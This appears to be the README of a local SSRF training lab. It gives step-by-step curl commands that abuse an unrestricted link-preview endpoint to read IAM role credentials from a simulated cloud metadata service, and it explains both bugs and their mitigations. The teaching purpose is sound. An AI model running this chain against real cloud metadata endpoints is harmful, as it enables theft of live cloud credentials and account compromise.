# Cloud Metadata SSRF — Easy

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Easy — unauthenticated metadata service (IMDSv1-style)

## Objective

CloudNotes' link-preview feature fetches any URL with no restriction.
This VM has a cloud instance metadata service running on it — find the
IAM role attached to the instance, then steal its temporary
credentials.

Flag: embedded in the stolen credentials' `Token` field —
`FLAG{cloud_metadata_ssrf_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12301
```

Visit: `http://localhost:12301`

## Real-World Context

This is arguably the single highest-impact SSRF variant that exists.
Every major cloud provider runs an instance metadata service reachable
only from the VM itself — on AWS it's historically lived at
`169.254.169.254`. Before protections like AWS's IMDSv2 existed (2019+),
this endpoint required zero authentication: anything that could make
the VM issue an HTTP request to that address — a vulnerable "fetch a
URL" feature being the classic case — could walk away with live,
valid cloud credentials for whatever IAM role was attached to that
instance. Multiple major real-world breaches trace directly back to
exactly this chain: basic SSRF → metadata service → stolen credentials
→ full cloud account compromise.

## Tools to Use

- **Burp Suite** (Repeater) — fetch the role list, then the credentials
- **curl** — drive the whole chain directly

## Hints

1. This lab simulates the metadata service on `localhost:19301` rather
   than the real `169.254.169.254` (a link-local address that needs
   explicit network configuration to bind — not something worth asking
   you to set up for a local lab). The paths match the real AWS IMDS
   structure.
2. `GET /latest/meta-data/iam/security-credentials/` lists the IAM role
   name attached to the instance — no auth needed.
3. `GET /latest/meta-data/iam/security-credentials/<role-name>` returns
   that role's live temporary credentials — also no auth needed.

## Curl Hints

```bash
# Step 1 — discover the role name:
curl -s -G http://localhost:12301/webhook-test \
  --data-urlencode "url=http://localhost:19301/latest/meta-data/iam/security-credentials/"

# Step 2 — steal its credentials:
curl -s -G http://localhost:12301/webhook-test \
  --data-urlencode "url=http://localhost:19301/latest/meta-data/iam/security-credentials/CloudNotesInstanceRole"
```

## What's Actually Happening (read after solving)

```js
app.get('/webhook-test', async (req, res) => {
  const r = await fetch(url);   // 🚨 no restriction, same bug as Lab 1 Easy
});

metaApp.get(`/latest/meta-data/iam/security-credentials/${ROLE_NAME}`, (req, res) => {
  res.json({ AccessKeyId: '...', SecretAccessKey: '...', Token: '...' });  // 🚨 no auth check
});
```

Two bugs compound here: the SSRF itself (identical root cause to every
other lab in this category), and a metadata service that trusts network
position alone as authentication — "if you can reach me, you must be
the instance." SSRF breaks that assumption completely. Real mitigation
requires BOTH sides: restrict what the application can fetch (the
theme of this whole category), AND harden the metadata service itself
to require proof of a legitimate local caller — which is exactly what
the next tier is about.
